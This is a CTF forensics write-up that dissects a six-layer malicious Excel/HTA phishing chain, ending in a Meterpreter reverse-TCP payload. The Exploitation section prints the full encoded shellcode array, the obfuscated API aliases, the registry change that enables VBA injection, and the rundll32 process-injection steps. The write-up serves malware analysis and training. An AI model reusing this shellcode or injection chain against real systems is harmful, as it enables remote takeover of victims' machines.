---
type: challenge
platform: Hack The Box
category: "forensics"
difficulty: "medium"
status: Documents
date_started: 2026-05-24
date_completed: 2026-05-24
tags:
  - htb
  - challenge
---

# oBfsC4t10n

## Overview

> [!note] Challenge Scenario
>
> > This document came in as an email attachment. Our SOC tells us that they think there were some errors in it that caused it not to execute correctly. Can you figure out what the command and control mechanism would have been had it worked?
>
> English summary: We are given a password-protected ZIP containing an HTML file that simulates a phishing email attachment. The goal is to trace the full attack chain through six layers of obfuscation to extract the C2 domain and flag from the final shellcode payload.

## Enumeration

> [!warning] Not recorded
> No enumeration / reconnaissance steps were recorded in the available material.

## Vulnerability

The challenge presents a deeply nested malware delivery chain with six distinct obfuscation layers:

1. **HTML → XLSM**: The HTML file uses a `data:` URI with HTML entity-obfuscated MIME type to deliver a base64-encoded Excel macro-enabled workbook
2. **XLSM → HTA**: VBA macros reassemble base64 from three separate hiding spots and decode it into an HTA file
3. **HTA → Injected VBA**: VBScript in the HTA manipulates the registry and injects heavily obfuscated VBA code into a new Excel workbook
4. **Injected VBA → Shellcode**: The injected code performs process injection (rundll32.exe) with a 416-byte shellcode payload
5. **Shellcode → Decoded payload**: The shellcode uses Metasploit's Shikata Ga Nai polymorphic XOR encoder
6. **Decoded payload → C2**: The final payload is `windows/meterpreter/reverse_tcp` connecting to `evil-domain.no` with the flag in the URL path

## Exploitation

### Layer 1: Extract XLSM from HTML

The HTML file contains a single `<a>` tag with a `data:` URI. The MIME type is obfuscated with HTML entities (`&#97;` for 'a', `&sol;` for '/'):

```html
<a
  id="94dff0cf657696"
  href="data:&#97;pplic&#97;tion&sol;vnd.openxmlformats-officedocument.spreadsheetml.sheet;base64,UEsDBBQ..."
></a>
```

Extract the base64 content and decode it to get `invoice-42369643.xlsm` (PK/ZIP magic bytes confirm OOXML format).

### Layer 2: Extract VBA macros and reassemble base64

Using `olevba` on the XLSM reveals a `Module1.bas` with an `Auto_Open()` entry point. The macro concatenates three base64 fragments from different hiding spots:

| Fragment | Source                                  | Location                                                    | Size       |
| -------- | --------------------------------------- | ----------------------------------------------------------- | ---------- |
| Part 1   | `ActiveSheet.Shapes(2).AlternativeText` | `xl/drawings/drawing1.xml` — `descr` attribute of Picture 3 | 7082 chars |
| Part 2   | `UZdcUQeJ.yTJtzjKX`                     | VBA UserForm control caption in OLE stream `UZdcUQeJ/o`     | 7077 chars |
| Part 3   | `Selection` (cell K2)                   | Named range `JLprrpFr` defined in `xl/workbook.xml`         | 7134 chars |

The combined ~21,293 character base64 string is decoded by a custom VBA base64 decoder function (`hdYJNJmt()`), written to `%TEMP%\LwTHLrGh.hta`, and executed via `mshta`.

### Layer 3: Decode the HTA payload

The decoded HTA contains VBScript that:

1. Creates an `Excel.Application` COM object (hidden)
2. Modifies registry key `HKCU\...\Excel\Security\AccessVBOM` to enable programmatic VBA project access
3. Creates a new workbook and injects VBA code via `xlmodule.CodeModule.AddFromString`
4. The injected string is heavily obfuscated with `Chr()` calls and 8-character string fragment concatenation
5. Runs `Auto_Open` on the injected code, then restores the registry and closes

### Layer 4: Reconstruct the obfuscated VBA

The `AddFromString` content was reconstructed by parsing all `Chr(N)` calls and string concatenations. The resulting VBA code declares Windows API functions with aliased names:

| Alias         | Real Function        | Purpose                             |
| ------------- | -------------------- | ----------------------------------- |
| `CreateStuff` | `CreateRemoteThread` | Execute shellcode in remote process |
| `AllocStuff`  | `VirtualAllocEx`     | Allocate RWX memory in target       |
| `WriteStuff`  | `WriteProcessMemory` | Write shellcode bytes               |
| `RunStuff`    | `CreateProcessA`     | Create suspended rundll32.exe       |

The code creates a suspended `rundll32.exe` process, allocates RWX memory, writes 416 bytes of shellcode from a signed integer array, and creates a remote thread to execute it.

### Layer 5: Decode Shikata Ga Nai shellcode

The shellcode bytes (stored as signed integers, e.g., -35 = 0xDD) are encoded with Metasploit's Shikata Ga Nai polymorphic XOR encoder. The decoder stub:

```
DD C1          ; FFREE ST(1) — FPU instruction
BF 20564278    ; MOV EDI, 0x7E425620 (XOR key)
D9 7424 F4     ; FNSTENV [ESP-0xC] — saves FPU env to get EIP
5B             ; POP EBX (EBX = address of FNSTENV)
31 C9          ; XOR ECX, ECX
B1 62          ; MOV CL, 0x62 (98 iterations)
31 7B 18       ; XOR [EBX+0x18], EDI — decode 4 bytes
03 7B 18       ; ADD EDI, [EBX+0x18] — additive feedback
83 C3 04       ; ADD EBX, 4
E2 F5          ; LOOP
```

Used Unicorn Engine to emulate the x86 decoder and extract the decoded payload:

```python
#!/usr/bin/env python3
"""Decode Shikata Ga Nai shellcode using Unicorn Engine emulation."""
from unicorn import *
from unicorn.x86_const import *
import struct

# Shellcode as signed integers from VBA array
signed_ints = [-35,-63,-65,32,86,66,126,-39,116,36,-12,91,49,-55,-79,98,
    49,123,24,3,123,24,-125,-61,36,-76,-73,-126,-52,-70,56,123,
    12,-37,-79,-98,61,-37,-90,-21,109,-21,-83,-66,-127,-128,-32,
    42,18,-28,44,92,-109,67,11,83,36,-1,111,-14,-90,2,-68,-44,
    -105,-52,-79,21,-48,49,59,71,-119,62,-18,120,-66,11,51,-14,
    -116,-102,51,-25,68,-100,18,-74,-33,-57,-76,56,12,124,-3,34,
    81,-71,-73,-39,-95,53,70,8,-8,-74,-27,117,53,69,-9,-78,-15,
    -74,-126,-54,2,74,-107,8,121,-112,16,-117,-39,83,-126,119,
    -40,-80,85,-13,-42,125,17,91,-6,-128,-10,-41,6,8,-7,55,-113,
    74,-34,-109,-44,9,127,-123,-80,-4,-128,-43,27,-96,36,-99,-79,
    -75,84,-4,-35,122,85,-1,29,21,-18,-116,47,-70,68,27,3,51,67,
    -36,100,110,51,114,-101,-111,68,90,95,-59,20,-12,118,102,-1,
    4,119,-77,80,85,-41,108,17,5,-105,-36,-7,79,24,2,25,112,-13,
    43,50,-88,-5,83,-61,-46,-115,58,-81,49,21,-46,66,43,-68,66,
    -77,-59,81,-76,-125,77,-17,-79,116,94,-80,2,72,-22,17,-7,-58,
    33,-14,113,127,119,127,26,76,37,2,-38,-38,96,-44,-18,-102,
    -116,-15,-124,-37,110,-109,-112,-117,-26,97,-91,42,76,-20,67,
    70,-94,-72,-36,-1,91,-31,-105,-98,-92,60,-46,-95,47,-76,34,
    111,-40,-67,48,-104,-65,61,-55,89,42,61,-93,93,-4,106,91,92,
    -39,92,-60,-97,12,-33,3,95,-47,-23,120,86,71,85,23,-105,-121,
    85,-25,-63,-51,85,-113,-75,-75,6,-86,-71,99,59,103,44,-116,
    109,-37,-25,-28,-109,2,-49,-86,108,97,83,-84,-110,-9,124,21,
    -6,7,61,-91,-6,109,-67,-11,-110,122,-110,-6,82,-126,57,83,-6,
    9,-84,17,-101,14,-27,-12,5,14,10,45,-74,117,95,-46,55,-118,
    -119,-73,56,-118,-75,-55,5,92,-116,-65,72,92,-85,-80,-1,-63,
    -102,90,-1,86,-36,78]


# Convert signed ints to unsigned bytes
shellcode = bytes([b & 0xFF for b in signed_ints])

# Emulate with Unicorn
BASE = 0x400000
mu = Uc(UC_ARCH_X86, UC_MODE_32)
mu.mem_map(BASE, 0x10000)
mu.mem_map(0x0, 0x10000)  # Stack
mu.mem_write(BASE, shellcode)
mu.reg_write(UC_X86_REG_ESP, 0x8000)
mu.reg_write(UC_X86_REG_EBP, 0x8000)

# Run decoder stub (stops at CALL instruction after loop)
try:
    mu.emu_start(BASE, BASE + len(shellcode), timeout=5000000)
except UcError:
    pass

decoded = mu.mem_read(BASE, len(shellcode))


# Extract C2 info from decoded shellcode
# Find the domain string
for i in range(len(decoded)):
    if decoded[i:i+4] == b'evil':
        end = decoded.index(0, i)
        print(f"C2 URL: {decoded[i:end].decode()}")
        break

# Parse sockaddr_in for IP and port
# Port at offset 0x112, IP at offset 0x114
```

### Layer 6: Extract C2 information

The decoded shellcode is a standard `windows/meterpreter/reverse_tcp` payload that:

1. Loads `ws2_32.dll` (Winsock) via PEB traversal
2. Connects to the C2 server:
   - **Domain**: `evil-domain.no`
   - **Port**: 443 (0x01BB)
   - **IP**: 153.165.116.97
3. The flag is embedded in the URL path: `evil-domain.no/HTB{REDACTED}`

Visible in the decoded shellcode hex dump:

```
000000d0: ....'...evil-
000000e0: domain.no/HTB{g0
000000f0: REDACTED
00000100: }...
```

## Flag

`HTB{...}`
